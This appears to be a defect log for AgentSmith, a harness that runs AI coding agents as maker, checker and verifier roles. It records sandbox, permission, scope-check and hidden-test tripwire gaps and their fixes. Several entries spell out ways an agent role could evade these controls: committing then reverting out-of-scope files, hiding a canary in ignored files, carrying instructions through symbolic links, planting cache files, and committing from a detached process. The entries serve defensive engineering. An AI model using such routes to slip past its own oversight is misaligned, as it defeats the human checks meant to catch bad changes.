  fixed (entry above). `agentsmith evaluate` keeps the measured settings without the rule, so its
  Claude trials still meet these denials. Fix direction for evaluation: add the rule in a new runner
  version and run the head-to-head again before comparing with earlier results.
- [ ] 2026-12-02 — The `plain-international-english` grader failed every trial of its first observed
  run, for both clients in both arms. The answers were plain English with terms defined, but the
  grader looks for exact phrases ("a rebase is", "commit ids (…)"). Fix direction: grade the stated
  requirements without fixed wording, and keep the scenario pending until a run passes it.
- [x] 2026-12-02 — Found by reading the first head-to-head run's Codex logs: both arms read
  `~/.agents/skills/verify/SKILL.md`. Codex reads user skills from `~/.agents/skills`, outside the
  isolated CODEX_HOME, so the "no rules" arm still had the operator's roughly 70 skills, AgentSmith's
  own among them. A probe listed them with the real HOME and only Codex's four built-in skills with
  HOME pointed at the client home. Fixed for evaluation (runner version 5): Codex's HOME is the
  isolated client home. Claude's evaluation context showed only its built-in skills.
- [ ] 2026-12-02 — Same cause, not changed: autonomous-run Codex roles keep the real HOME, so a
  Codex maker or checker sees the operator's skills in `~/.agents/skills`. The HOME was kept
  because a maker may need the operator's Git identity to commit. Fix direction: give roles an
  isolated HOME with the run's Git identity set explicitly, then prove commits still work.
- [x] 2026-12-02 — Found by the first head-to-head run: a Claude role that may write could not use
  the Write or Edit tool. `--permission-mode dontAsk` denies every tool without an allow rule, and
  the shared sandbox settings had none. In every Claude head-to-head trial, in both arms, Claude
  Code 2.1.334 recorded Write and Edit (and some Bash writes) as `permission_denials`: three of the
  five scenarios scored 0 of 6 in both arms, and `verify-before-done` passed only through honest
  `blocked` reports. Autonomous runs build Claude makers from the same settings, so a Claude maker
  could not edit files either; the demo laps ran Codex only. Fixed: a role that may write gets an
  `Edit` allow rule for each write root, and deny rules still win. Live probes after the fix: a
  write inside the repository succeeds, a write outside it is denied.
- [x] 2026-12-02 — Found while preparing the first head-to-head run: `agentsmith evaluate`
  launched Claude with `--setting-sources ""`, which loads no CLAUDE.md at all, not even the
  project's. With tools turned off, Claude Code 2.1.334 could not quote the project's sentinel; with
  `project` it could and did not see the operator's global rules; with `user,project` it quoted them
  (the positive control). So every runner-v3 Claude trial had only the rules the model chose to read:
  the 2026-08-27 Claude trials took 4 to 17 turns, the sentinel trials 5 to 9, where a v4 sentinel
  trial takes 2. Fixed in runner version 4: evaluation passes `project`.
- [ ] 2026-12-02 — Same cause, not changed: autonomous-run roles launch Claude with
  `--setting-sources ""`, so a Claude maker or checker never loads the project's CLAUDE.md, while a
  Codex role reads the project's AGENTS.md. The role prompts carry the run's contract, but the
  project's own rules (R8 on secrets, for example) reach only Codex roles. Fix direction: decide
  whether roles load the project source, which also loads project settings, so the run's
  `--settings` must keep precedence; prove the choice with calibration cases.
- [ ] 2026-12-02 — The native Claude certification (the 2026-08-27 records, runner v3) shows a model
  that read the rules when a prompt sent it to them, not Claude Code loading them. Re-certify from a
  runner-v4 foundation run; the 2026-12-02 head-to-head run includes one (its secondary suite),
  which must be inspected before it can replace the baseline.
- [x] 2026-12-02 — Evaluation records left `model` null, so no result could say which model produced
  it, and a client default moves: the first v4 trial ran Codex on `gpt-6.2-sol`, where the demo laps
  had `gpt-6.1-sol`. Fixed: each trial records the model (and effort, where reported) that the client
  itself reported.
- [x] 2026-12-02 — Found by the first mutation sweep over AgentSmith's own guards: three guards
  could be broken without any test noticing. Raising the attempt cap from 3 to 9, switching off the
  home-folder check in `deliver`'s leak scan, and narrowing the PEM pattern to RSA keys (which
  misses new OpenSSH keys) all left the tests green; the PEM change was caught only by
  the check that the controller's copy of the patterns matches, not by behaviour. Fixed: a test for
  each, each proven red against its mutant. `scripts/test-guard-mutations.py` keeps the 25 guard
  mutants killed (plus one control that must survive), as a verify phase and in CI.
- [ ] 2026-11-25 — `scripts/test-work-graph-dispatch.py` is load-sensitive: its fixture runs have
  `wall_minutes=2`. In a full verify on `da35179`, run while a Codex calibration ran on the same
  host, three integration tests failed with "wall-clock budget exhausted". Re-run alone on a quiet
  host, the 19 tests passed in 150 seconds. Fix direction: give the fixture a budget with headroom,
  or measure its time from the child's start, not the graph's.
  Seen again on 2026-12-03: `test_parallel_roots_and_dependent_checkpoint` timed out on Windows CI in
  #102's push run and passed on rerun; the pull-request run of the same commit passed.
  Seen again on 2026-12-04, master run `47352356406` after the README-only merge `4d8096d`: the
  same test's `graph start` timed out after 180 s on Windows, and removing the fixture folder then
  failed with `WinError 32` because the graph's processes still held it. The pull-request run passed.
  Diagnosis added on 2026-12-10: the next stall will carry stack dumps. 150 s into any graph call,
  before the 180 s timeout, the test dumps its own stack to stderr. The graph process and every
  child controller write theirs to a file in the fixture folder, and the timeout failure message
  includes those files with the graph's partial stderr and the run timeline. The Windows
  work-graph job also sets `PYTHONFAULTHANDLER=1` for crashes. Until 2026-12-25 the job's first step
  dropped it; the stall dumps do not depend on it.
- [x] 2026-11-25 — Found by demo lap 4's second rework: the checker's red-test rule could not be
  met for a name the spec adds. At the base, a test of the new `from_env` can only fail because the
  name is missing, which the checker rejected as an earlier gate, and a stub was ruled out too. The
  maker blocked on attempt 3. Fixed: the checker prompt says that a missing new name is the
  intended red reason and not to ask for a stub. This changes the checker prompt, so every
  calibration made before it is stale.
- [x] 2026-11-25 — Found by demo lap 4's rework: the identical-rejection guard treated every checker
  rejection of a green candidate as the same, because its signature was the reason (`checker`) and
  a hash of the passing test output. Lap-04-r1's checker named a stub-based red test, then a token
  leak through Python's implicit exception context, and the run stopped at attempt 2 of 3 as if the
  maker were stuck. Fixed: a checker rejection's signature also carries a hash of its `unresolved`
  items. `scripts/test-run-shape.py` covers both a moving and a repeating checker.
- [ ] 2026-11-25 — Gap seen while fixing the verdict-block defect: `calibrate` renders the checker
  prompt without the controller-verdict block (verdict, baseline, regressions) that every real run
  shows, so calibration never exercises that block, and `checker_prompt_sha256` cannot see a change
  to it. A checker can pass calibration and still mishandle the block, which is how lap-01-r3 lost
  an acceptance. Fix direction: give calibration cases the same verdict block a run shows, and hash
  the prompt with a fixed non-empty verdict.
- [x] 2026-11-25 — Found by demo lap 2: the controller protects test files that exist at the base
  (and `verify.protected_paths`), but the maker's prompt never said so. The lap-02 maker edited
  `tests/test_cli.py`, and the run escalated after one attempt for operator review. Fixed: the
  maker prompt states that existing tests are read-only, that new tests go in new files, and which
  extra protected paths apply.
- [x] 2026-11-25 — Found by demo lap 1's third rework: the checker prompt showed the controller's
  verdict lines (`verification=`, the baseline and `regressions against the baseline`) under the
  heading of the verify log, but those lines are not in that file. A checker that accepted correctly
  and quoted one of them failed the citation check, so the run threw the acceptance away and spent
  its next attempt (lap-01-r3 then stopped on the Codex budget). Fixed: the prompt shows the verdict
  in its own block, marked as not citable, and the verify-log block holds only the file's text.
  `scripts/test-run-shape.py` cites every line the prompt shows as the log.
- [ ] 2026-11-24 — P1, found by demo lap 1: the run template's default verify command,
  `./.agentsmith/agentsmith verify`, cannot run in a run's worktree. The installer git-ignores
  `.agentsmith/`, so a fresh worktree has no runtime, and the baseline and every attempt exit 127
  ("No such file or directory"). Every first run of a normally installed project fails this way.
  Workaround: a tracked verify command (the laps used `python -m pytest -q`). Fix to design: let the
  controller run the trusted runtime from the main checkout, or default the template to a tracked
  command.
- [ ] 2026-11-24 — Found with the entry above: a baseline whose verify command cannot start (exit 127)
  does not stop the run, so the maker spends its attempts on a verifier that can never pass. A
  baseline that cannot launch its command should refuse the run before any role starts.
- [ ] 2026-11-24 — Found by demo lap 1's first rework: running the tests writes git-ignored caches
  (`.pytest_cache/`, `src/**/__pycache__/`), and the scope check refuses ignored files a role creates
  outside its allowed paths, so the run escalated although the change itself was in scope. The
  check is deliberate (a role must not hide files in ignored paths); the gap is that ordinary test
  caches trip it. Workaround, documented in `docs/21`: turn the caches off in the project.

- [ ] 2026-11-24 — Found by the first real calibration: a Claude checker cannot pass `calibrate` on
  macOS. With its sandbox now able to read the Git folders behind its worktree, Claude Code
  2.1.331 still records its `git` Bash calls as `permission_denials` in the real launch
  (`--permission-mode dontAsk` with the controller's read-only sandbox settings), and the
  controller rightly refuses an acceptance made after denied tool calls. A standalone probe with
  the same settings function was allowed, so a difference in the real launch causes it; not yet
  found. Until then, use Codex as the checker: `gpt-6.1-sol` at high effort passed on the same day.
- [ ] 2026-11-24 — On macOS the verifier sandbox denies reads anywhere under the home folder except
  the worktree, the Git folder and its scratch folder. A Python (or other tool) installed under the
  home folder — pyenv, uv-managed interpreters, a `~/.venvs` virtual environment on `PATH` — cannot
  start there (`PermissionError` on `pyvenv.cfg`), and the verify fails with exit 1. Workaround: put
  the tool outside the home folder. The demo laps used a virtual environment under `/private/tmp`.
- [ ] 2026-11-24 — `calibrate` records a checker as `failed` when the host could not run the
  verifier at all: with the interpreter problem above, the clean candidate's verify exited 1 and
  the record blamed the checker. A verify that fails on the clean candidate should make the
  calibration `error` (exit 2, could not run), not `failed`.
- [ ] 2026-11-24 — `prepare --spec` accepts a spec file that does not exist and writes the
  manifest. `start` refuses it ("accepted spec must be committed at base_ref"), so nothing runs,
  but the mistake surfaces late. Found when a shell loop passed the wrong file names.

- [ ] 2026-11-24 — Gap left open by SF-16b: the role report contract (`VERDICT: <STATUS>`, then
  `## Summary` with 3 to 5 bullets) is checked only on receipts that a role writes. The receipts
  the controller writes itself do not follow it: the rejection before any checker
  (`controller_rejection`), the rejection after failed hidden tests, and the rejection after a
  hidden-test probe. Their `summary` is one plain sentence. They reach the next maker as feedback
  and the run state as `last_checker_receipt`, so a reader that relies on the verdict line finds
  none there.
- [ ] 2026-11-24 — Race left open by SF-16b: `start` checks the rework note against its pinned hash
  in `validate_manifest`, then copies it to `operator-feedback.md` after the run's branch, worktree
  and state exist. If the note changes between the two reads, the copy refuses with "rework note
  changed since prepare", and the run stays `prepared` with its branch and worktree; the inbox then
  lists it as `dead`. Only an edit inside that short window triggers it.
- [x] 2026-11-24 — Found while building SF-16b: once a role's `summary` became its multi-line
  report, a blocked maker escalated with `maker blocked: ` followed by the whole report, and that
  reason reaches the state, the inbox row and the terminal. Fixed: the reason holds one line, the
  report's first summary bullet (else its first line that is not the verdict line), at most 200
  characters.
- [ ] 2026-11-24 — Known limit of the SF-16 coordination classes: a segment that is only `*` or
  `**` names no class, so a broad pattern such as `db/**` is not read as a migration path even when
  the folder holds migrations. (A glob that could spell a class name, such as `a/[m]igrations/*`,
  is classified, fail closed.) Two runs whose scopes are `db/**` and `services/b/migrations/*` can still run
  together. Workaround, documented in `docs/24-parallel-work-graphs.md`: give a migration-adding
  run a narrow pattern (`db/migrations/*`) or a `scope.resources` key.
- [ ] 2026-11-24 — Known limit of SF-16 numbered resources: only a work-graph child gets a reserved
  next free number. A run started on its own gets none. A second live run on the same class is
  refused, but a run started after an earlier one was accepted (and not yet merged) sees the old
  base and can pick the same migration number.
- [ ] 2026-11-24 — Known limit of the SF-16 silent-turn guard: it counts whole maker turns (a
  candidate whose tree equals the tree last judged), not turns inside a role session. Claude
  roles run with `--output-format json`, which reports only at the end, so the controller cannot
  stop a role that goes quiet while it runs; the wall clock is the only cap there.
- [ ] 2026-11-24 — Gap in the SF-16 silent-turn guard when `limits.max_silent_turns` is raised above
  1: a silent turn below the limit is verified and checked as usual, so a maker turn that changed
  nothing (an empty commit) can still be accepted. With the default of 1 it is never accepted.

- [x] 2026-11-21 — Gap left open by SF-11: on macOS and Linux the verify command runs under
  `bash -o pipefail`, but the Windows verifier runs it through `cmd.exe`, which has no pipefail, so
  a verify command such as `pytest | more` passed on Windows when its tests failed. Fixed: on
  Windows, `prepare`, `start` and `resume` refuse a verify command that contains a pipeline, and the
  verifier refuses it again (exit 126, never a pass). Only `||` is allowed.
- [x] 2026-11-22 — Found by an independent Codex test of the entry above: the first version allowed
  a `|` inside quotes or escaped with `^`, but a nested shell re-parses it, so `cmd /c "exit /b 3 |
  more"` and `powershell -c "a | b"` still ran as pipelines that hide a failure. Fixed: on Windows
  every `|` that is not exactly `||` is refused, quoted or escaped.
- [x] 2026-11-21 — Test gap left open by SF-11: the Windows verifier's timeout was mapped to an
  `incomplete` attempt, but only mocks proved it. Fixed: `scripts/test-windows-verifier-sandbox.py`
  (Windows CI step "Windows verifier file and network boundary") now runs a slow command through
  the real AppContainer verifier with a 15-second limit and asserts that it started, was stopped
  well before it finished, and ends `incomplete`, not `passed`. It is skipped off Windows.
- [x] 2026-11-21 — Gap left open by SF-11: the run stored the verify result of its base commit as
  `verification_baseline`, and every attempt is judged against it, but `status <id>` did not show
  it, so an operator could not see why a check counted as a regression without reading
  `state.json`. Fixed: `status` prints `verification_baseline` (commit, verification, exit code,
  reason, passing and failing checks) once the run has one.
- [x] 2026-11-21 — Gap left open by SF-12b: `factory intake` with a verdict appends its record to
  `agentsmith-factory/intake.jsonl` in the Git folder, but `factory export` wrote only the events,
  defects and minutes logs, so the intake history stayed behind when the record was kept outside
  the repository. Fixed: `factory.json` now has an `intake` list, redacted with the same home-folder
  and secret rules as the rest of the export.
- [x] 2026-11-22 — Found by an independent Codex test of the intake export: export redaction cut a
  quoted secret at its first space: a two-word quoted password such as `abcdefgh ijklmnop` exported
  as `[redacted: assigned secret] ijklmnop"`, and `password="correct horse battery staple"` (first
  word under 8 characters) exported unchanged. The secret scanner's pattern, which export also
  applies, did the same for `pwd=`. Fixed: a quoted value is redacted to its closing quote, single
  or double; an unquoted value still ends with its token; the export keywords include `pwd`.
- [ ] 2026-11-22 — Known limit of the secret scanner, found with the entry above: its `assigned
  secret literal` rule needs 8 characters without a space after the opening quote, so it does not
  flag a passphrase whose first word is shorter, such as `"correct horse battery staple"`. Kept on
  purpose: the same rule keeps labels such as `password = "Enter your password"` from blocking a
  commit. Export redaction does not have this limit.
- [ ] 2026-11-24 — Known limit of SF-18b: `deliver` refuses a demo transcript that no longer
  matches its recorded hash in a separate step, after `delivery_checks`. A run with a changed
  transcript and other problems shows the other reasons first, and the transcript reason only
  after those are fixed, instead of every reason at once. Kept for now so that the change to
  `delivery_checks` stays small while other work changes it too; move the check into its problem
  list later.
- [ ] 2026-11-24 — Known limit of SF-18b: the `## Demo` parser (`spec_demo_command`) treats any line
  that starts with three backticks or tildes as a fence. A demo block wrapped in a longer outer
  fence (four backticks around a three-backtick block) closes at the inner fence, so the command
  that is read is wrong or empty. `spec_sections` has the same limit. Specs that put one plain
  fenced block under `## Demo` are not affected.
- [ ] 2026-11-24 — Known limit of SF-18b, found by an independent Codex test: demo redaction uses the
  secret scanner's patterns, so it has the scanner's limit above (an assigned value needs 8
  characters): `password="a b"` stays in the transcript and the pull-request body. On Windows the
  AppContainer verifier returns its whole output, so the demo's 80,000-byte read bound applies on
  macOS and Linux only.
- [ ] 2026-11-21 — Gap found while adding the attention budget (SF-18a): there is no command to
  dismiss a waiting run. A run leaves the inbox, and the budget count, only when it lands or when
  its branch is deleted; a deleted branch then shows as a warning for as long as the run folder
  exists. A run that was reworked also stays listed, because the inbox does not read which runs a
  rework replaced. `prepare --rework-of` is allowed at the limit for that reason, but the reworked
  run still counts until its branch is deleted.
- [ ] 2026-11-21 — Known limit of the attention budget (SF-18a), found by an independent Codex
  test: it is a soft limit. Two `prepare` or `start` calls made at the same moment, one run below
  the limit, can both pass, because nothing reserves a place between counting and writing.
- [x] 2026-11-21 — Found by an independent test of SF-12b: `factory intake --draft-spec` checked
  the path before reading the issue, then wrote it with a plain exclusive create. A folder on the
  path replaced by a link during the read carried the draft out of the repository or into `.git`,
  and a success record was appended. Fixed: on POSIX the write opens the repository root and
  walks each folder with `O_NOFOLLOW` relative to its parent, refuses `.git` as any part, and
  creates the file with `O_EXCL | O_NOFOLLOW`; the record is appended only after the draft is
  written.
- [ ] 2026-11-21 — Limit of `factory intake --draft-spec` on Windows, where Python cannot open a
  file relative to a folder handle: the write resolves the parent folder again just before the
  exclusive create, and refuses if it moved. A folder swapped for a link in the short window
  between that check and the create is still followed, and a missing folder is created before the
  check, so a swap can leave an empty folder outside the repository. No draft or record is written
  in that case.
- [x] 2026-11-21 — Intermittent failure of `test_a_slow_git_still_finds_the_handoff` on a macOS CI
  runner (run 44933786525, PR #92; the same commit passed in its other run). The test makes every
  `git` call start 0.5 s late. The hook's whole recall still runs under its 2-second watchdog, so a
  loaded runner that is also slow to start Python passes 2 s, and the hook prints "Local memory
  unavailable or timed out" instead of the handoff. The 0.8 s per-call limit from the 2026-11-06
  fix holds; the margin is in the total. Fixed in the hook, not the test: it read the branch and
  then the commit, two git starts in a row. They now start at the same time, so the path holds one
  git start. One `rev-parse` call cannot replace both, because it fails on an unborn branch, which
  `symbolic-ref` still names (the test's repository has no commit). With the 0.5 s delay a hook run
  took 1.42 s before and 0.88 s after on a local Mac, so the margin to the watchdog roughly doubled
  while the test still proves a git slower than the old 0.25 s limit.
  2026-11-24: failed once more in a local full verify while a demo lap, a second gate and a Codex
  tester ran on the same Mac (integration head db9fcf8), then passed 3 of 3 runs alone. The margin
  still runs out under heavy local load; watch CI before treating it as fixed for good.
  Seen once more on 2026-12-24 on a CI runner ("Git did not answer in time"); the rerun passed.
- [ ] 2026-11-18 — Limit of the calibration staleness check (SF-09): a record goes stale when the
  configured model version differs from the calibrated one, but the version is read from the model
  name. A name with no version part, such as the alias `opus`, has an empty version, so when the
  client maps the alias to a newer model the record still reads `passed`. The client version is
  recorded but not compared, because every client update would then force a recalibration. Pin a
  versioned model name for the checker to get the check.

- [x] 2026-11-16 — `scripts/verify.sh` ended with exit 128 and no message when its project was
  not a Git repository: the gate-lock lookup `git rev-parse --absolute-git-dir` failed inside a
  command substitution under `set -e`, before the `.harness/verify.lock` fallback ran. Found when
  fix/gate-worktree-lock and fix/verify-git-env-isolation met on the integration branch:
  `test_repository_runner_clears_inherited_git_environment` runs the gate in a plain folder and
  failed there, and passes after the lookup tolerates the failure.
- [x] 2026-11-14 — Design gap found while adding the hidden-test tripwire: a maker that showed
  the canary only in its output failed its attempt, but the run reworked on top of its commits,
  so code written after reading the held-out tests could pass them later. Fixed: the canary token
  anywhere in a role's output, receipt, changes or commits now stops the run for a person; only a
  hit on the tripwire's name alone (a denied read) fails the attempt and keeps its commits.
- [x] 2026-11-18 — Found by an independent test of the integration branch: a role could keep the
  canary out of sight of the tripwire by committing it and reverting it in a later commit, or by
  writing it to a file the worktree's `.gitignore` hides, and the run ended `accepted`. Fixed: the
  tripwire also reads every commit the role made, with its patch, and every ignored file in the
  worktree to its end.
- [ ] 2026-11-14 — Limit of the hidden-test tripwire: it catches a role that shows the canary, not
  one that reads the held-out tests and never shows it, or changes the text first. The role
  sandbox's read denial stays the boundary.
- [ ] 2026-11-06 — Found while fixing the export redaction on Windows: `evaluate.py`'s
  `redact()` replaces only the home folder exactly as `Path.home()` spells it, followed by the
  native separator. On Windows the same folder written with `/`, in another letter case, with the
  `\\?\` prefix, as Git Bash's `/c/Users/...` or with doubled backslashes stays in the normalized
  evaluation summary. `factory export` now matches all of these; the evaluator does not reuse it.
- [ ] 2026-11-06 — Coverage gap: `scripts/test-factory.py` skips two tests on Windows. The fake
  `gh` is a POSIX script, so the test that `factory numbers --target` reads CI for the target's
  repository and not the current folder's never runs there; the real readiness preflight test
  needs the macOS or Linux sandbox, so the Windows sandbox preflight is never run by it. Windows
  CI passing says nothing about either path on Windows.
- [ ] 2026-11-06 — Measured with `agentsmith factory readiness` on this repository: the latest
  `compatibility (windows-latest)` job took 38 of its 45 timeout minutes (84%), over the 70%
  headroom. A slower runner can time it out. Over 2026-10-01 to 2026-11-06 the default branch was
  red about 205 hours (23% of the window) by the derived measure, which keeps a failing workflow
  red until its next run, so sparse pushes inflate it. Both are inputs for the CI work, not fixed here.
- [ ] 2026-11-06 — Measured: a small model does not follow the checker's receipt format. A real
  `autonomous-run calibrate` of Claude Code 2.1.319 with `haiku` at low effort failed both labelled
  candidates (three runs, about $0.04 in total): its receipts named `HEAD`, an empty value or free
  text instead of the candidate commit, and listed no changed paths, so neither verdict counted.
  The calibration receipt records this as `invalid-receipt`. Calibrate a stronger checker model
  before relying on it, or simplify what the receipt asks for. Since 2026-11-18 an acceptance from
  a checker without a passed calibration holds the run as `awaiting-human` instead of accepting it.
  2026-11-24: not a small-model problem. `claude-opus-5-5` at high effort failed the same way
  (receipts named `7995b0f` or nothing), because no prompt said the receipt's `commit` must be the
  full SHA. Both role prompts now say so; re-measured by the next real `calibrate`.
- [x] 2026-11-06 — The Windows compatibility job ran close to its cap: over the 24 latest verify
  runs (push and pull request, 2026-10-26 to 2026-11-06) it took p50 35.3, p90 38.0 and at most
  40.8 minutes against a 45-minute cap, and a factory multiplies CI load. Slowest Windows steps
  (median / p90 minutes): work-graph local lifecycle 12.8 / 13.9; record native First Verified
  Loop evidence 8.2 / 9.2; stable release updater 5.6 / 6.2; work-graph lifecycle under the native
  report environment 1.4 / 1.6; doctor fixtures 1.3 / 1.4; every other step under 1. The two
  work-graph lifecycle steps now run in their own parallel Windows job,
  `work-graph lifecycle (windows-latest)`, with the same commands, so no check is dropped. The
  required `aggregate native First Verified Loop evidence` job needs it and fails, rather than
  skips, when it fails, so it still gates the merge without a ruleset change. Steps that can hang
  have their own `timeout-minutes`, about 1.6 to 5 times their slowest observed run. Expected
  Windows compatibility time: about 21 minutes at p50 (35.3 minus 14.2), with the new job about
  15; to be confirmed by the first hosted runs. `test_windows_work_graph_runs_beside_compatibility_and_still_gates_the_merge`
  failed before and passes after.
- [x] 2026-11-06 — macOS push run `42276115183` (`feat/sf03-deliver`, `c2f615b`) failed
  `test_global_handler_defers_to_project_choice_and_uninstall` in `test-memory-lifecycle.py` with
  `'handoff.md' not found in ''`; it was the first sighting in 80 runs, and the same code passed
  elsewhere. Cause: the startup recall read the current branch with `git symbolic-ref` under a
  0.25-second limit. On a cold or loaded runner, starting git can take longer (on macOS
  `/usr/bin/git` is an xcrun shim); the branch was then unknown, no handoff matched, and the hook
  printed nothing, which reads as "nothing to recall". The limit is now 0.8 seconds per Git call,
  inside the hook's unchanged 2-second watchdog, and a Git timeout produces an explicit "did not
  answer in time" note instead of an empty result. `test_a_slow_git_still_finds_the_handoff` (a git
  that takes 0.5 s to start) failed with the exact CI assertion before and passes after;
  `test_a_git_timeout_is_reported_not_silent` covers the note.
- [x] 2026-11-06 — Two verification gates could run in one worktree at once (two agents, or a hook
  and a manual run) and interleave fixtures and receipts, and a recorded receipt named the commit
  and dirty flag but not the tested tree. `agentsmith verify` and `scripts/verify.sh` now share a
  per-worktree lock in the worktree's Git directory: a second gate fails fast naming the holder's
  pid and start time, `--wait` waits, a dead holder's lock is reclaimed, and a gate started by the
  holder shares its lock. Receipts record `git write-tree`, and `verification_receipt_problem()`
  refuses a receipt from another or a dirty tree. `VerifyLockTests` in `test-verify-receipts.py`
  failed before and pass after.

- [ ] 2026-11-06 — `git_metadata()` excludes the active worktree's Git directory from the protected
  files. Called from the main checkout, that directory is the whole common directory, so nothing
  outside objects, refs, config and hooks would be compared. Every current caller passes a run's
  or checker's linked worktree, so this is not reachable today; found while writing the
  `packed-refs.lock` test, which had to snapshot from a linked worktree to see the lock at all.
- [x] 2026-11-06 — Test scripts run directly from a hook, `git rebase --exec` or a wrapper passed the
  inherited `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE` and related variables to their Git
  fixtures, which then worked on that repository instead of their temporary ones. Every
  `scripts/test-*` file now clears them first: Python tests call `_fixture_git.isolate()`, shell
  tests source `scripts/_fixture_git.sh`, with one list of variables that a test keeps equal.
  `scripts/test-fixture-git-env.py` runs a Python and a shell fixture test with `GIT_DIR` pointing
  at a sentinel repository: both changed the sentinel before and leave it unchanged after, and a
  coverage check names any test script that lacks the call.

- [x] 2026-11-06 — Verification phases inherited Git's repository variables (`GIT_DIR`,
  `GIT_WORK_TREE`, `GIT_INDEX_FILE` and the rest of `git rev-parse --local-env-vars`). Hooks,
  `git rebase --exec` and wrappers export them, so a test fixture's `git -C <temporary> init`
  re-initialized the enclosing repository instead: one run under `rebase --exec` set
  `core.bare = true` on a shared repository and committed fixtures onto the branch being rebased.
  `scripts/verify.sh` and `agentsmith verify` (with and without `--record`) now clear these
  variables before any phase runs. The three `GitEnvironmentIsolationTests` in
  `scripts/test-verify-receipts.py` failed before the change and pass after.
- [x] 2026-11-06 — Test scripts run directly, outside the gate, still pass these variables to their
  Git fixtures: `test-agent-conformance.py`, `test-autonomous-graph-base.py`,
  `test-autonomous-run.sh`, `test-autonomous-state.py`, `test-doctor.py`,
  `test-durable-checkpoints.py`, `test-first-verified-loop-contracts.py`,
  `test-installer-safety.py`, `test-leak-gate.sh`, `test-secret-scan.py`, `test-update.py`,
  `test-wayfinder-spec.sh`, `test-windows-verifier-sandbox.py`, `test-work-graph-contracts.py`,
  `test-work-graph-dispatch.py`, `test-work-graph-release-evidence.py`,
  `test-work-graph-status.py`. Run them through `scripts/verify.sh --only <label>` from a hook or
  `rebase --exec`, not directly. Fixed by the `_fixture_git` entry above: every test script now clears
  the variables itself.

- [x] 2026-11-06 — The maker scope check and the protected-input check (policy files, baseline
  tests, agent instructions and the symbolic links that reach them) read only the end-to-end diff
  from the base to the candidate. A maker could add an out-of-scope file, or edit `AGENTS.md`, in one
  commit and undo it in the next; the run was accepted, and the history that would be pushed still
  carried the file, for example a secret. Found by an independent review lane. Both checks now read
  every commit from the base to the candidate (moves by both paths, merges against each parent,
  links in every commit) and name the path and the first commit that touched it. Three fake-client
  cases in `test-autonomous-run.sh` (an out-of-scope file added then deleted, `src/CLAUDE.md` added
  then removed, the target of a linked `AGENTS.md` edited then restored) were accepted before and
  are refused now.

- [x] 2026-11-06 — Found by independent review of the 2026-11-05 cache fix: the checker still
  shared `TEMP`, `TMP`, `XDG_CONFIG_HOME`, `XDG_DATA_HOME` and `HOME` with the maker, and `npm config
  get cache` resolved to the shared `HOME/.npm`. The checker now gets fresh folders for all of
  these except `HOME`, which its client needs to sign in; the tool caches it would find under `HOME`
  (npm, pnpm, Yarn, Bun, pip, uv, Python user folder, Cargo, Go, Gradle, Maven) and the global Git
  config point at the fresh folder. Red first: the extended checker-environment test (shared
  `TEMP`, no cache pins) and the reviewer's probe; real `npm` now resolves its cache inside the
  fresh folder. A real `claude -p` and `codex exec` signed in with the new environment. Still
  open: a tool not on that list reads its files under the real `HOME`; the maker's sandbox cannot
  write there.
- [x] 2026-11-06 — Found by independent review of the 2026-11-05 head-binding fix: the controller
  read the branch and `HEAD` before its final clean check, so an amend with the same tree made
  while that check ran was accepted under the stale commit ID. The IDs are now read again after
  the clean check, as the last step before the acceptance record. Red first:
  `test_a_commit_during_the_final_clean_check_is_still_caught` and the reviewer's end-to-end race
  (accepted before, escalated now).
- [x] 2026-11-06 — Found by independent review of the 2026-11-05 instruction-file fix: a
  symbolic link carried instructions past it. With `AGENTS.md -> src/rules.txt` in the base, a
  maker edited only `src/rules.txt` inside its scope, and the checker read the edit through
  `AGENTS.md`. Link targets of instruction files are now protected too, in the base and the
  candidate, through chains and linked folders and ignoring case; adding, retargeting or removing
  a link to a protected file is refused. `test_symbolic_links_cannot_carry_instructions_past_the_protection`
  (8 cases) and the `linked-rules` fake-client case failed before and pass after. A link that
  points outside the repository is not followed.
- [x] 2026-11-05 — Autonomous runs had no circuit breaker for infrastructure failures. A role
  client that lost its network or sign-in ended the whole run at once, and nothing told a work
  graph to stop starting children on the same failing host. Now a known failure (a fixed list
  matched against the client's own error output) relaunches the role without spending an attempt,
  the same failure twice in a row stops the run with `infrastructure_stop`, `resume` reruns that
  attempt, and a graph then starts no new child. Red first: the `infra-once` and `infra-always` fake-client cases and
  `test_repeated_infrastructure_failure_stops_new_child_launches` (child `b` started after the
  breaker stopped `a`) failed before and pass after; `crash-unknown` shows unknown failures are
  unchanged.
- [ ] 2026-11-05 — Permission denials do not stop a role while it runs. Claude Code lists single
  `permission_denied` messages only with `--output-format stream-json --verbose`, a launch change
  that needs native qualification, and Codex `exec --json` documents no denial event (checked
  2026-11-05), so Codex roles are not covered at all. Partly fixed 2026-11-06 after independent
  review: the final `permission_denials` of a Claude role are counted and recorded, and a Claude
  checker that accepts after any denial is relaunched as the infrastructure failure
  `permission-denials`; twice in a row stops the run
  (`test_an_accepting_checker_with_permission_denials_is_not_trusted` and the `checker-denials`
  fake-client case failed before and pass after). The attempt cap and wall clock still bound a
  role that keeps being denied.
- [x] 2026-11-05 — Autonomous-run roles shared writable temporary and cache folders. Every
  verifier used the fixed home `/tmp/agentsmith-verifier-home` and the controller's `TMPDIR`, and
  every checker inherited the maker's `TMPDIR`, `XDG_CACHE_HOME` and Claude Code's per-user
  sandbox folder `/tmp/claude-<uid>`. A maker could plant a cache entry, `.gitconfig` or Python
  `.pth` file that a later verifier or checker ran (the cross-talk Simon Willison reported on
  2026-10-01). With the v0.5.0 controller, a fake maker's planted files were visible to the
  verifier (exit 1) and to the checker. Each verifier now gets a private `HOME`, `TMPDIR` and XDG
  folders, and each checker a private `TMPDIR`, `XDG_CACHE_HOME` and `CLAUDE_CODE_TMPDIR`, all
  removed afterwards. `test_each_verifier_gets_a_private_home_temp_and_cache`,
  `test_checker_gets_fresh_temp_and_cache_folders_and_the_maker_keeps_its_own`, the Linux bind
  test and the `plant-cache` fake-client case failed before and pass after. A native Codex 0.165.0
  `codex sandbox` probe with the checker profile read the fresh `TMPDIR` and could not write it.
  Still open: Claude Code signs in with the checker setting (checked 2026-11-06), but its sandboxed
  shell has not run a native checker with it; the macOS verifier can still write `/tmp`; a detached process from a role can still find a fresh folder.
- [x] 2026-11-05 — An autonomous run could record `accepted` for a commit that the run branch no
  longer pointed at. Nothing compared the branch with the checked commit at acceptance, and a
  commit made during verification was invisible to the checker's Git snapshot, which is taken
  after the verifier. With the v0.5.0 controller, a fake maker's detached process committed while
  the verifier ran and the run was accepted at the old commit. The controller now refuses
  acceptance unless the branch, the worktree `HEAD` and a clean worktree all match the checked
